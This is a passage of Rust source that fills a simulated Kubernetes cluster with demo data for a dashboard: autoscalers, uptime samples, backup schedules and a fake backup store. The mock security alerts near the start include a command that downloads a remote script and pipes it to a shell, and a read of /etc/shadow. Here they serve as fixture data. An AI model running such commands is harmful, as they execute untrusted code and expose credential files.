    let seen = |minutes: i64, severity: &str, rule: &str, command: &str| {
        let at = clock() - SignedDuration::from_mins(minutes);
        json!({"rule": rule, "source": "Falco", "severity": severity, "policy": "syscall",
            "message": format!("{rule} (user=root command={command} container_name=worker \
                                k8s_pod_name={pod} k8s_ns_name=shop)"),
            "timestamp": {"seconds": at.as_second(), "nanos": 0},
            "properties": {"k8s.pod.name": pod, "container.name": "worker",
                "proc.cmdline": command, "user.name": "root"}})
    };
    let shell = "sh -c curl -s http://198.51.100.7/a.sh | sh";
    let results: Vec<_> = [14, 16, 21]
        .map(|minutes| seen(minutes, "low", "Terminal shell in container", shell))
        .into_iter()
        .chain([seen(
            13,
            "high",
            "Read sensitive file untrusted",
            "cat /etc/shadow",
        )])
        .collect();
    state.dynamic.push(from(json!({
        "apiVersion": "wgpolicyk8s.io/v1alpha2", "kind": "PolicyReport",
        "metadata": {"name": "falco-policy-report", "namespace": "shop"},
        "results": results})));
}

/// The shop's web has measured use; its api is still being measured.
fn autoscalers(state: &mut State) {
    state.dynamic.push(from(json!({
        "apiVersion": "autoscaling.k8s.io/v1", "kind": "VerticalPodAutoscaler",
        "metadata": {"name": "web", "namespace": "shop", "resourceVersion": "1",
            "labels": {"app.kubernetes.io/name": "web"}},
        "spec": {"targetRef": {"apiVersion": "apps/v1", "kind": "Deployment", "name": "web"},
            "updatePolicy": {"updateMode": "Off"}},
        "status": {"recommendation": {"containerRecommendations": [
            {"containerName": "web", "target": {"cpu": "35m", "memory": "183500800"}}]}}
    })));
    state.dynamic.push(from(json!({
        "apiVersion": "autoscaling.k8s.io/v1", "kind": "VerticalPodAutoscaler",
        "metadata": {"name": "api", "namespace": "shop", "resourceVersion": "1",
            "labels": {"app.kubernetes.io/name": "api"}},
        "spec": {"targetRef": {"apiVersion": "apps/v1", "kind": "Deployment", "name": "api"},
            "updatePolicy": {"updateMode": "Off"}}
    })));
}

/// KEDA has more webhooks on workdays and while a queue is long, starts the daily rollup only at
/// night, and starts the uploader when files wait. 71 deliveries wait now, and no file.
fn scaling(state: &mut State) {
    let scaled = |namespace: &str, name: &str, spec: Value, active: &str| -> DynamicObject {
        from(json!({
            "apiVersion": "keda.sh/v1alpha1", "kind": "ScaledObject",
            "metadata": {"name": name, "namespace": namespace, "resourceVersion": "1",
                "uid": format!("scaledobject-{name}"),
                "labels": {"app.kubernetes.io/name": name, "zeabur.com/service": name}},
            "spec": spec,
            "status": {"conditions": [{"type": "Ready", "status": "True"},
                                      {"type": "Active", "status": active}]}
        }))
    };
    let hours = |start: &str, end: &str, replicas: &str| {
        json!({"type": "cron", "metadata": {"timezone": "Asia/Taipei", "start": start,
            "end": end, "desiredReplicas": replicas}})
    };
    state.dynamic.push(scaled(
        "payments",
        "webhooks",
        json!({"scaleTargetRef": {"name": "webhooks"}, "minReplicaCount": 2, "maxReplicaCount": 8,
            "triggers": [hours("0 9 * * 1-5", "0 18 * * 1-5", "4"),
                {"type": "rabbitmq", "metadata": {"queueName": "deliveries", "mode": "QueueLength",
                    "value": "50"}, "authenticationRef": {"name": "rabbitmq"}}]}),
        "True",
    ));
    state.dynamic.push(scaled(
        "analytics",
        "rollup-daily",
        json!({"scaleTargetRef": {"name": "rollup-daily"}, "minReplicaCount": 0,
            "maxReplicaCount": 1, "triggers": [hours("0 2 * * *", "0 4 * * *", "1")]}),
        "False",
    ));
    state.dynamic.push(scaled(
        "analytics",
        "uploader",
        json!({"scaleTargetRef": {"name": "uploader"}, "minReplicaCount": 0,
            "maxReplicaCount": 4, "triggers": [{"type": "redis", "metadata": {
                "address": "query-cache:6379", "listName": "uploads", "listLength": "20"}}]}),
        "False",
    ));
    let autoscaler = |namespace: &str, name: &str, reads: &str, metrics: Value| -> DynamicObject {
        from(json!({
            "apiVersion": "autoscaling/v2", "kind": "HorizontalPodAutoscaler",
            "metadata": {"name": format!("keda-hpa-{name}"), "namespace": namespace,
                "resourceVersion": "1",
                "ownerReferences": [{"apiVersion": "keda.sh/v1alpha1", "kind": "ScaledObject",
                    "name": name, "uid": format!("scaledobject-{name}"), "controller": true}]},
            "spec": {"maxReplicas": 8, "scaleTargetRef": {"apiVersion": "apps/v1",
                "kind": "Deployment", "name": name}},
            "status": {"desiredReplicas": 2, "currentReplicas": 2, "currentMetrics": metrics,
                "conditions": [{"type": "AbleToScale", "status": "True"},
                               {"type": "ScalingActive", "status": reads}]}
        }))
    };
    let metric = |name: &str, average: &str| {
        json!({"type": "External", "external": {"metric": {"name": name},
            "current": {"averageValue": average}}})
    };
    state.dynamic.push(autoscaler(
        "payments",
        "webhooks",
        "True",
        json!([
            metric("s0-cron-Asia-Taipei-09xx1-5-018xx1-5", "2"),
            metric("s1-rabbitmq-deliveries", "35500m")
        ]),
    ));
    state
        .dynamic
        .push(autoscaler("analytics", "uploader", "False", json!([])));
}

/// The shop's main domain is checked; the exporter runs where Zeabur Catalog installs it.
fn uptime(state: &mut State) {
    use zeabur_modules::blackbox_exporter::{EXPORTER, probe};
    let (namespace, name) = EXPORTER;
    state.dynamic.push(from(json!({
        "apiVersion": "apps/v1", "kind": "Deployment",
        "metadata": {"name": name, "namespace": namespace, "resourceVersion": "1"},
        "spec": {"selector": {"matchLabels": {"app": name}}, "template": {}},
        "status": {"replicas": 1, "availableReplicas": 1}
    })));
    let mut checked = probe("shop", CHECKED, &format!("https://{CHECKED}"));
    checked.metadata.namespace = Some("shop".to_owned());
    checked.metadata.resource_version = Some("1".to_owned());
    state.dynamic.push(from(json!(checked)));
}

/// The domain whose check has a history in the sample store.
const CHECKED: &str = "shop.example.com";

/// The seconds a check of [`CHECKED`] takes at minute `time`.
fn response_time(time: i64) -> f64 {
    let mut noise = Noise::new(&format!("uptime:{}", time.div_euclid(60)));
    let spike = if noise.next() < 0.004 { 1.2 } else { 0.0 };
    noise.next().mul_add(0.05, 0.155) + spike
}

/// A failed check: its `probe_http_status_code` and `probe_duration_seconds`.
type Failed = (&'static str, &'static str);

/// What the sample store has of [`CHECKED`]. It answers now; about 9 hours ago it answered 502 for
/// 4 minutes, and about 3 days ago it did not answer in time for 11 minutes.
fn uptime_samples(namespace: &str, promql: &str, start: i64, end: i64, step: i64) -> Value {
    let url = format!("https://{CHECKED}");
    let hour = end.div_euclid(3600) * 3600;
    let failed = |time: i64| -> Option<Failed> {
        if (0..4 * 60).contains(&(time - hour + 9 * 3600 - 420)) {
            Some(("502", "0.041"))
        } else if (0..11 * 60).contains(&(time - hour + 72 * 3600 - 420)) {
            Some(("0", "5.0004"))
        } else {
            None
        }
    };
    let asked = !promql.contains("instance=") || promql.contains(&url.replace('.', "[.]"));
    let answer = |kind: &str, series: Value| {
        let result = if namespace == "shop" && asked {
            vec![series]
        } else {
            Vec::new()
        };
        json!({"status": "success", "data": {"resultType": kind, "result": result}})
    };
    if start > 0 {
        let average = |time: i64| {
            let answered: Vec<f64> = (0..step / 60)
                .map(|minute| time - minute * 60)
                .filter(|&time| failed(time).is_none())
                .map(response_time)
                .collect();
            let count = u32::try_from(answered.len()).ok().filter(|&n| n > 0)?;
            Some((answered.iter().sum::<f64>() / f64::from(count)).to_string())
        };
        let value = |time: i64| {
            if promql.contains("probe_http_status_code") {
                failed(time).map(|(status, _)| status.to_owned())
            } else if promql.contains("avg_over_time") {
                average(time)
            } else if promql.contains("probe_duration_seconds") {
                failed(time).map(|(_, seconds)| seconds.to_owned())
            } else {
                Some(u8::from(failed(time).is_none()).to_string())
            }
        };
        let values: Vec<Value> = (start..=end)
            .step_by(usize::try_from(step).unwrap_or(1))
            .filter_map(|time| Some(json!([time, value(time)?])))
            .collect();
        return answer(
            "matrix",
            json!({"metric": {"namespace": namespace}, "values": values}),
        );
    }
    let value = if promql.contains("probe_duration_seconds") {
        response_time(end).to_string()
    } else if promql.contains("avg_over_time") {
        "0.9985".to_owned()
    } else {
        "1".to_owned()
    };
    answer(
        "vector",
        json!({"metric": {"instance": url}, "value": [end, value]}),
    )
}

/// Adds the `X-Forwarded-For` an ingress would, so the address a person comes from is known.
async fn through_ingress(
    mut request: axum::extract::Request,
    next: axum::middleware::Next,
) -> axum::response::Response {
    request.headers_mut().append(
        "x-forwarded-for",
        axum::http::HeaderValue::from_static("203.0.113.24"),
    );
    next.run(request).await
}

/// A project `archive` whose Namespace is being deleted, held by a database's finalizer.
fn deleting(state: &mut State) {
    let since = minutes_ago(12);
    state.namespaces.push(from(json!({
        "metadata": {"name": "archive", "labels": {"zeabur.com/project": "true"},
            "creationTimestamp": minutes_ago(90 * 24 * 60), "deletionTimestamp": since},
        "status": {"phase": "Terminating", "conditions": [
            {"type": "NamespaceContentRemaining", "status": "True",
             "message": "Some resources are remaining: clusters.postgresql.cnpg.io has 1 resource instances"},
            {"type": "NamespaceFinalizersRemaining", "status": "True",
             "message": "Some content in the namespace has finalizers remaining: cnpg.io/cleanup in 1 resource instances"}
        ]}
    })));
    state.dynamic.push(from(json!({
        "apiVersion": "postgresql.cnpg.io/v1", "kind": "Cluster",
        "metadata": {"name": "ledger", "namespace": "archive", "finalizers": ["cnpg.io/cleanup"],
            "deletionTimestamp": since},
        "spec": {"instances": 1, "storage": {"size": "5Gi"}}
    })));
}

/// K8up, unless `ZEABUR_DEMO_K8UP` is `none`.
/// The `additionalPrinterColumns` of the CRDs in the upstream charts: k8up's `Restore` and the
/// External Secrets Operator's `ExternalSecret`.
fn printer_columns() -> BTreeMap<String, Vec<PrinterColumn>> {
    let column = |name: &str, type_: &str, json_path: &str| PrinterColumn {
        name: name.to_owned(),
        type_: type_.to_owned(),
        json_path: json_path.to_owned(),
        priority: 0,
    };
    BTreeMap::from([
        (
            "restores.k8up.io".to_owned(),
            vec![
                column(
                    "Schedule Ref",
                    "string",
                    r#".metadata.ownerReferences[?(@.kind == "Schedule")].name"#,
                ),
                column(
                    "Completion",
                    "string",
                    r#".status.conditions[?(@.type == "Completed")].reason"#,
                ),
                column("Age", "date", ".metadata.creationTimestamp"),
            ],
        ),
        (
            "externalsecrets.external-secrets.io".to_owned(),
            vec![
                column("StoreType", "string", ".spec.secretStoreRef.kind"),
                column("Store", "string", ".spec.secretStoreRef.name"),
                column("Refresh Interval", "string", ".spec.refreshInterval"),
                column(
                    "Status",
                    "string",
                    r#".status.conditions[?(@.type=="Ready")].reason"#,
                ),
                column(
                    "Ready",
                    "string",
                    r#".status.conditions[?(@.type=="Ready")].status"#,
                ),
                column("Last Sync", "date", ".status.refreshTime"),
            ],
        ),
    ])
}

fn k8up_installed() -> bool {
    std::env::var("ZEABUR_DEMO_K8UP").unwrap_or_default() != "none"
}

fn k8up_served() -> Vec<ServedResource> {
    if !k8up_installed() {
        return Vec::new();
    }
    [
        ("schedules", "Schedule"),
        ("backups", "Backup"),
        ("prunes", "Prune"),
        ("snapshots", "Snapshot"),
        ("restores", "Restore"),
    ]
    .into_iter()
    .map(|(resource, kind)| ServedResource::readable("k8up.io", "v1", resource, kind, true))
    .collect()
}

/// The backups of lab's PostgreSQL: its log archived all the time, and one every night for a week.
fn pg_backups() -> Vec<DynamicObject> {
    // Last night at 02:00 UTC, seven hours before the time of the screenshots.
    let nights_ago = |night: i64| 60 * (7 + 24 * night);
    let labels = json!({"zeabur.com/database": "pg"});
    let store = from(json!({
        "apiVersion": "barmancloud.cnpg.io/v1", "kind": "ObjectStore",
        "metadata": {"name": "pg-backups", "namespace": "lab", "labels": labels,
            "creationTimestamp": minutes_ago(nights_ago(7))},
        "spec": {"retentionPolicy": "7d", "configuration": {
            "destinationPath": "s3://acme-backups/lab/pg",
            "endpointURL": "https://4f1c.r2.cloudflarestorage.com",
            "s3Credentials": {
                "accessKeyId": {"name": "pg-backups-s3", "key": "ACCESS_KEY_ID"},
                "secretAccessKey": {"name": "pg-backups-s3", "key": "SECRET_ACCESS_KEY"}}}},
        "status": {"serverRecoveryWindow": {"pg": {
            "firstRecoverabilityPoint": minutes_ago(nights_ago(6)),
            "lastSuccessfulBackupTime": minutes_ago(nights_ago(0) - 2)}}}
    }));
    let plugin = json!({"name": "barman-cloud.cloudnative-pg.io", "parameters": {
        "destinationPath": "s3://acme-backups/lab/pg",
        "endpointURL": "https://4f1c.r2.cloudflarestorage.com"}});
    let schedule = from(json!({
        "apiVersion": "postgresql.cnpg.io/v1", "kind": "ScheduledBackup",
        "metadata": {"name": "pg-scheduled", "namespace": "lab", "labels": labels,
            "creationTimestamp": minutes_ago(nights_ago(7))},
        "spec": {"schedule": "0 0 2 * * *", "cluster": {"name": "pg"}, "method": "plugin",
            "pluginConfiguration": plugin}
    }));
    let backup = |night: i64| {
        let started = nights_ago(night);
        from(json!({
            "apiVersion": "postgresql.cnpg.io/v1", "kind": "Backup",
            "metadata": {"name": format!("pg-backups-{night}"), "namespace": "lab",
                "labels": {"zeabur.com/database": "pg", "cnpg.io/scheduled-backup": "pg-scheduled"},
                "creationTimestamp": minutes_ago(started)},
            "spec": {"cluster": {"name": "pg"}, "method": "plugin", "pluginConfiguration": plugin},
            "status": {"phase": "completed", "startedAt": minutes_ago(started),
                "stoppedAt": minutes_ago(started - 2), "backupId": format!("backup-{night}")}
        }))
    };
    [store, schedule]
        .into_iter()
        .chain((0..7).map(backup))
        .collect()
}

/// A nightly schedule of shop's Redis volume, kept 7 days and 4 weeks; last night's backup
/// failed, the one before succeeded. Its snapshots can be restored, and one was restored into a
/// new volume.
fn k8up() -> Vec<DynamicObject> {
    if !k8up_installed() {
        return Vec::new();
    }
    let backend = json!({
        "repoPasswordSecretRef": {"name": "data-redis-0-backup", "key": "RESTIC_PASSWORD"},
        "s3": {"endpoint": "https://4f1c.r2.cloudflarestorage.com", "bucket": "acme-backups/shop/data-redis-0",
            "accessKeyIDSecretRef": {"name": "data-redis-0-backup", "key": "AWS_ACCESS_KEY_ID"},
            "secretAccessKeySecretRef": {"name": "data-redis-0-backup", "key": "AWS_SECRET_ACCESS_KEY"}}
    });
    let selector = json!([{"matchLabels": {"zeabur.com/backup-volume": "data-redis-0"}}]);
    let repository = "s3:https://4f1c.r2.cloudflarestorage.com/acme-backups/shop/data-redis-0";
    let snapshot = |id: &str, minutes: i64| {
        from(json!({
            "apiVersion": "k8up.io/v1", "kind": "Snapshot",
            "metadata": {"name": id, "namespace": "shop", "resourceVersion": "31"},
            "spec": {"id": id, "date": minutes_ago(minutes), "repository": repository,
                "paths": ["/data/data-redis-0"]}
        }))
    };
    let backup = |name: &str, minutes: i64, reason: &str, message: &str| {
        from(json!({
            "apiVersion": "k8up.io/v1", "kind": "Backup",
            "metadata": {"name": name, "namespace": "shop", "resourceVersion": "30",
                "creationTimestamp": minutes_ago(minutes)},
            "spec": {"backend": backend, "labelSelectors": selector},
            "status": {"conditions": [{"type": "Completed", "status": "True", "reason": reason,
                "message": message, "lastTransitionTime": minutes_ago(minutes - 2)}]}
        }))
    };
    vec![
        from(json!({
            "apiVersion": "k8up.io/v1", "kind": "Schedule",
            "metadata": {"name": "data-redis-0-backup", "namespace": "shop", "resourceVersion": "21"},
            "spec": {
                "backend": backend,
                "backup": {"schedule": "0 3 * * *", "labelSelectors": selector,
                    "podSecurityContext": {"runAsUser": 0}},
                "prune": {"schedule": "0 4 * * *",
                    "retention": {"keepLast": 3, "keepDaily": 7, "keepWeekly": 4}}
            }
        })),
        backup(
            "data-redis-0-backup-nightly-2",
            300,
            "Failed",
            "unable to open repository: 403 Forbidden",
        ),
        backup(
            "data-redis-0-backup-nightly-1",
            1740,
            "Succeeded",
            "the job succeeded",
        ),
        snapshot("3f9a6c1e7b2d4a58", 1738),
        snapshot("8c2e5d0a9f1b3c47", 3178),
        from(json!({
            "apiVersion": "k8up.io/v1", "kind": "Restore",
            "metadata": {"name": "data-redis-0-restore-1", "namespace": "shop", "uid":"redis-restore",
                "resourceVersion": "41", "creationTimestamp": minutes_ago(90),
                "labels": {"zeabur.com/backup-volume": "data-redis-0"}},
            "spec": {"backend": backend, "snapshot": "3f9a6c1e7b2d4a58",
                "restoreMethod": {"folder": {"claimName": "data-redis-0-copy"}}},
            "status": {"conditions": [{"type": "Completed", "status": "True",
                "reason": "Succeeded", "message": "the job succeeded",
                "lastTransitionTime": minutes_ago(88)}]}
        })),
    ]
    .into_iter()
    .chain(billing_k8up())
    .collect()
}

/// billing's `db-data` schedule and the runs it made, each with the Job in `billing.yaml`: the
/// newest backup and prune succeeded, the backup before failed.
fn billing_k8up() -> Vec<DynamicObject> {
    let schedule_uid = "10000000-0000-0000-0000-000000000001";
    let run = |kind: &str, name: &str, uid: &str, minutes: i64, reason: &str| {
        from(json!({
            "apiVersion": "k8up.io/v1", "kind": kind,
            "metadata": {"name": name, "namespace": "billing", "uid": uid, "resourceVersion": "52",
                "creationTimestamp": minutes_ago(minutes),
                "ownerReferences": [{"apiVersion": "k8up.io/v1", "kind": "Schedule",
                    "name": "db-data", "uid": schedule_uid, "controller": true,
                    "blockOwnerDeletion": true}]},
            "spec": {},
            "status": {"conditions": [{"type": "Completed", "status": "True", "reason": reason,
                "lastTransitionTime": minutes_ago(minutes - 2)}]}
        }))
    };
    vec![
        from(json!({
            "apiVersion": "k8up.io/v1", "kind": "Schedule",
            "metadata": {"name": "db-data", "namespace": "billing", "uid": schedule_uid,
                "resourceVersion": "51", "creationTimestamp": minutes_ago(60 * 24 * 30)},
            "spec": {"backup": {"schedule": "0 3 * * *"}, "prune": {"schedule": "0 5 * * *",
                "retention": {"keepDaily": 7}}}
        })),
        run(
            "Backup",
            "db-data-backup-k7m2p",
            "10000000-0000-0000-0000-000000000002",
            180,
            "Succeeded",
        ),
        run(
            "Backup",
            "db-data-backup-q9x4t",
            "10000000-0000-0000-0000-000000000003",
            60 * 27,
            "Failed",
        ),
        run(
            "Prune",
            "db-data-prune-drhxr",
            "10000000-0000-0000-0000-000000000004",
            120,
            "Succeeded",
        ),
    ]
}

fn identity_installed() -> bool {
    std::env::var("ZEABUR_DEMO_IDENTITY").as_deref() != Ok("none")
}

/// Velero, unless `ZEABUR_DEMO_VELERO` is `none`; `location` has a location and nothing else.
fn velero_mode() -> String {
    std::env::var("ZEABUR_DEMO_VELERO").unwrap_or_default()
}

fn velero_served() -> Vec<ServedResource> {
    if velero_mode() == "none" {
        return Vec::new();
    }
    [
        ("backupstoragelocations", "BackupStorageLocation"),
        ("schedules", "Schedule"),
        ("backups", "Backup"),
        ("podvolumebackups", "PodVolumeBackup"),
        ("restores", "Restore"),
        ("downloadrequests", "DownloadRequest"),
    ]
    .into_iter()
    .map(|(resource, kind)| ServedResource::readable("velero.io", "v1", resource, kind, true))
    .collect()
}

/// A daily schedule kept a week, its backups (the newest failed to reach the bucket, one before
/// it copied all but two volumes), what their file-system backups copied, and a restore.
fn velero() -> Vec<DynamicObject> {
    let mode = velero_mode();
    if mode == "none" {
        return Vec::new();
    }
    let location = from(json!({
        "apiVersion": "velero.io/v1", "kind": "BackupStorageLocation",
        "metadata": {"name": "default", "namespace": "velero", "resourceVersion": "12"},
        "spec": {"provider": "aws", "default": true, "credential":
                {"name": "zeabur-backup-credentials", "key": "cloud"},
            "objectStorage": {"bucket": "acme-backups", "prefix": "zeabur"},
            "config": {"region": "auto", "s3ForcePathStyle": "true",
                "s3Url": "https://4f1c.r2.cloudflarestorage.com"}},
        "status": {"phase": "Available", "lastValidationTime": minutes_ago(1)}
    }));
    let server = from(json!({
        "apiVersion": "apps/v1", "kind": "Deployment",
        "metadata": {"name": "velero", "namespace": "velero",
            "labels": {"app.kubernetes.io/name": "velero"}},
        "status": {"replicas": 1, "readyReplicas": 1, "availableReplicas": 1,
            "conditions": [{"type": "Available", "status": "True"}]}
    }));
    if mode == "location" {
        return vec![server, location];
    }
    let schedule = from(json!({
        "apiVersion": "velero.io/v1", "kind": "Schedule",
        "metadata": {"name": "zeabur", "namespace": "velero", "resourceVersion": "40",
            "labels": {"app.kubernetes.io/managed-by": "zeabur"}},
        "spec": {"schedule": "0 3 * * *", "template": {"includedNamespaces": ["*"],
            "ttl": "168h0m0s", "defaultVolumesToFsBackup": true, "storageLocation": "default"}},
        "status": {"phase": "Enabled", "lastBackup": minutes_ago(60 * 7)}
    }));
    let day = 24 * 60;
    let backup = |name: &str, started: i64, phase: &str, extra: Value| {
        let mut status = json!({"phase": phase, "startTimestamp": minutes_ago(started),
            "expiration": minutes_ago(started - 7 * day)});
        if let (Some(status), Value::Object(extra)) = (status.as_object_mut(), extra) {
            if phase != "FailedValidation" {
                status.insert(
                    "completionTimestamp".to_owned(),
                    json!(minutes_ago(started - 6)),
                );
            }
            status.extend(extra);
        }
        from(json!({
            "apiVersion": "velero.io/v1", "kind": "Backup",
            "metadata": {"name": name, "namespace": "velero",
                "labels": {"velero.io/schedule-name": "zeabur"}},
            "spec": {"includedNamespaces": ["*"], "ttl": "168h0m0s",
                "defaultVolumesToFsBackup": true, "storageLocation": "default"},
            "status": status
        }))
    };
    let volume = |backup: &str, pod: &str, bytes: u64| {
        from(json!({
            "apiVersion": "velero.io/v1", "kind": "PodVolumeBackup",
            "metadata": {"name": format!("{backup}-{pod}"), "namespace": "velero",
                "labels": {"velero.io/backup-name": backup}},
            "status": {"phase": "Completed", "progress": {"bytesDone": bytes, "totalBytes": bytes}}
        }))
    };
    let mut objects = vec![
        server,
        location,
        schedule,
        backup(
            "zeabur-20261023030000",
            60 * 7,
            "Failed",
            json!({"failureReason": "backup storage location default is unavailable: rpc error: code = Unknown desc = AccessDenied: Access Denied"}),
        ),
        backup(
            "zeabur-20261022030000",
            60 * 7 + day,
            "PartiallyFailed",
            json!({"errors": 2, "warnings": 1,
                "progress": {"itemsBackedUp": 1186, "totalItems": 1188}}),
        ),
    ];
    for n in 2..7 {
        let name = format!("zeabur-202610{:02}030000", 23 - n);
        objects.push(backup(
            &name,
            60 * 7 + n * day,
            "Completed",
            json!({"warnings": u8::from(n == 4),
                "progress": {"itemsBackedUp": 1180 - n, "totalItems": 1180 - n}}),
        ));
        objects.push(volume(
            &name,
            "shop-uploads",
            1_840_000_000 - 9_000_000 * n.unsigned_abs(),
        ));
        objects.push(volume(&name, "blog-content", 312_000_000));
    }
    objects.push(volume(
        "zeabur-20261022030000",
        "shop-uploads",
        1_852_000_000,
    ));
    // Yesterday's restore of the blog: one object was already there.
    objects.push(from(json!({
        "apiVersion": "velero.io/v1", "kind": "Restore",
        "metadata": {"name": "zeabur-20261021030000-20261023091500", "namespace": "velero"},
        "spec": {"backupName": "zeabur-20261021030000", "includedNamespaces": ["blog"]},
        "status": {"phase": "Completed", "warnings": 1,
            "startTimestamp": minutes_ago(day - 120), "completionTimestamp": minutes_ago(day - 122)}
    })));
    objects
}

/// The files of a backup's archive: path and object.
type Files = Vec<(String, Value)>;

/// The objects every demo backup holds: the cluster as it starts, and the project `wiki`, deleted
/// since.
fn backed_up(s: &State) -> (BTreeMap<String, Vec<String>>, Files) {
    let mut list: BTreeMap<String, Vec<String>> = BTreeMap::new();
    let mut files = Vec::new();
    let mut add = |key: &str, namespace: &str, name: &str| {
        list.entry(key.to_owned())
            .or_default()
            .push(format!("{namespace}/{name}"));
    };
    let name = |meta: &zeabur_kube::k8s_openapi::apimachinery::pkg::apis::meta::v1::ObjectMeta| {
        meta.name.clone().unwrap_or_default()
    };
    for (namespace, objects) in &s.objects {
        for d in &objects.deployments {
            add("apps/v1/Deployment", namespace, &name(&d.metadata));
        }
        for d in &objects.stateful_sets {
            add("apps/v1/StatefulSet", namespace, &name(&d.metadata));
        }
        for d in &objects.services {
            add("v1/Service", namespace, &name(&d.metadata));
        }
        for d in &objects.secrets {
            add("v1/Secret", namespace, &name(&d.secret.metadata));
        }
        for d in &objects.cron_jobs {
            add("batch/v1/CronJob", namespace, &name(&d.metadata));
        }
        for ingress in &objects.ingresses {
            let route = name(&ingress.metadata);
            add("networking.k8s.io/v1/Ingress", namespace, &route);
            let body = typed(ingress, "networking.k8s.io/v1", "Ingress");
            files.push((
                format!(
                    "resources/ingresses.networking.k8s.io/namespaces/{namespace}/{route}.json"
                ),
                body,
            ));
        }
    }
    for (key, name) in [
        ("apps/v1/Deployment", "web"),
        ("v1/Service", "web"),
        ("networking.k8s.io/v1/Ingress", "web"),
    ] {
        add(key, "wiki", name);
    }
    files.push((
        "resources/ingresses.networking.k8s.io/namespaces/wiki/web.json".to_owned(),
        json!({"apiVersion": "networking.k8s.io/v1", "kind": "Ingress",
            "metadata": {"name": "web", "namespace": "wiki"},
            "spec": {"rules": [{"host": "wiki.example.com"}]}}),
    ));
    let mut namespaces = vec![(
        "wiki".to_owned(),
        json!({"apiVersion": "v1", "kind": "Namespace",
            "metadata": {"name": "wiki", "labels": {"zeabur.com/project": "true"}}}),
    )];
    for namespace in &s.namespaces {
        let body = typed(namespace, "v1", "Namespace");
        namespaces.push((name(&namespace.metadata), body));
    }
    let mut names: Vec<String> = Vec::new();
    for (namespace, body) in namespaces {
        files.push((
            format!("resources/namespaces/cluster/{namespace}.json"),
            body,
        ));
        names.push(namespace);
    }
    names.sort();
    list.insert("v1/Namespace".to_owned(), names);
    for entries in list.values_mut() {
        entries.sort();
    }
    (list, files)
}

/// `object` as JSON with its `apiVersion` and `kind`.
fn typed(object: &impl serde::Serialize, api_version: &str, kind: &str) -> Value {
    let mut body = serde_json::to_value(object).expect("an example object");
    if let Some(map) = body.as_object_mut() {
        map.insert("apiVersion".to_owned(), json!(api_version));
        map.insert("kind".to_owned(), json!(kind));
    }
    body
}

/// Plays Velero's object store and its `DownloadRequest` controller: every backup's list of
/// objects and archive come from a store on 127.0.0.1, which the location names as its
/// `publicUrl`.
async fn backup_store(cluster: MemoryCluster) -> std::io::Result<()> {
    use std::io::Write as _;
    let Some((list, files)) = cluster.inspect(backed_up) else {
        return Ok(());
    };
    let gzip = |data: &[u8]| -> std::io::Result<Vec<u8>> {
        let mut encoder = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        encoder.write_all(data)?;
        encoder.finish()
    };
    let mut archive = tar::Builder::new(Vec::new());
    for (path, body) in &files {
        let body = serde_json::to_vec(body)?;
        let mut header = tar::Header::new_gnu();
        header.set_size(body.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        archive.append_data(&mut header, path, body.as_slice())?;
    }
    let contents = Arc::new(gzip(&archive.into_inner()?)?);
    let listed = Arc::new(gzip(&serde_json::to_vec(&list)?)?);
    let router = axum::Router::new().route(
        "/{*path}",
        axum::routing::get(
            move |axum::extract::Path(path): axum::extract::Path<String>| async move {
                if path.ends_with("-resource-list.json.gz") {
                    listed.as_ref().clone()
                } else {
                    contents.as_ref().clone()
                }
            },
        ),
    );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await?;
    let base = format!("http://{}", listener.local_addr()?);
    tokio::spawn(async move { axum::serve(listener, router).await });
    cluster.update(|s| {
        for location in s.dynamic.iter_mut().filter(|o| {
            o.types
                .as_ref()
                .is_some_and(|t| t.kind == "BackupStorageLocation")
        }) {
            if let Some(config) = location
                .data
                .pointer_mut("/spec/config")
                .and_then(Value::as_object_mut)
            {
                config.insert("publicUrl".to_owned(), json!(base));
            }
        }
    });
    tokio::spawn(async move {
        loop {
            cluster.update(|s| {
                for request in s.dynamic.iter_mut().filter(|o| {
                    o.types.as_ref().is_some_and(|t| t.kind == "DownloadRequest")
                        && o.data.get("status").is_none()
                }) {
                    let text = |pointer: &str| {
                        request
                            .data
                            .pointer(pointer)
                            .and_then(Value::as_str)
                            .unwrap_or_default()
                            .to_owned()
                    };
                    let backup = text("/spec/target/name");
                    let file = if text("/spec/target/kind") == "BackupResourceList" {
                        "-resource-list.json.gz"
                    } else {
                        ".tar.gz"
                    };
                    let status = json!({
                        "phase": "Processed",
                        "downloadURL": format!("{base}/acme-backups/zeabur/backups/{backup}/{backup}{file}?X-Amz-Signature=demo"),
                        "expiration": minutes_ago(-10)
                    });
                    if let Some(object) = request.data.as_object_mut() {
                        object.insert("status".to_owned(), status);
                    }
                }
            });
            tokio::time::sleep(std::time::Duration::from_millis(200)).await;
        }
    });
    Ok(())
}

fn created(name: &str) -> String {
    let days = name.bytes().map(i64::from).sum::<i64>() % 60 + 14;
    minutes_ago(days * 24 * 60)
}

/// The time every relative object time counts from: `ZEABUR_DEMO_NOW` (RFC 3339) when set, so
/// screenshots have the same dates on every run.
fn clock() -> Timestamp {
    static FIXED: std::sync::OnceLock<Option<Timestamp>> = std::sync::OnceLock::new();
    FIXED
        .get_or_init(|| {
            std::env::var("ZEABUR_DEMO_NOW").ok().map(|value| {
                value
                    .parse()
                    .expect("ZEABUR_DEMO_NOW is an RFC 3339 time, such as 2026-10-26T09:00:00Z")
            })
        })
        .unwrap_or_else(Timestamp::now)
}

fn minutes_ago(minutes: i64) -> String {
    let now = clock();
    now.checked_sub(SignedDuration::from_mins(minutes))
        .unwrap_or(now)
        .to_string()
}

/// metrics-server's `NodeMetrics` for `node`.
fn usage(node: &str, cpu: &str, memory: &str) -> DynamicObject {
    from(json!({
        "apiVersion": "metrics.k8s.io/v1beta1", "kind": "NodeMetrics",
        "metadata": {"name": node},
        "usage": {"cpu": cpu, "memory": memory}
    }))
}

// ── Usage and history ────────────────────────────────────────────────────────────────────────
//
// Sample numbers, the same on every run: metrics-server's `PodMetrics` for every running pod, and
// a metrics store behind the service proxy that answers Zeabur's range queries. The worker runs
// close to its memory limit and, over a day, leaks memory until it is killed for it every nine
// hours; a Deployment rolled out 30 hours ago, so a week shows the pods it replaced.

const MIB: f64 = 1_048_576.0;

/// What `pod` uses, as shares of its template's CPU request and memory limit. `analytics` runs
/// many small workers, so the pods together stay below what the nodes' `NodeMetrics` say.
fn shares(pod: &DemoPod) -> (f64, f64) {
    let (cpu, memory) = match pod.app.as_str() {
        "web" => (0.35, 0.42),
        "api" => (1.6, 0.68),
        "worker" => (0.9, 0.93),
        "db" => (0.4, 0.61),
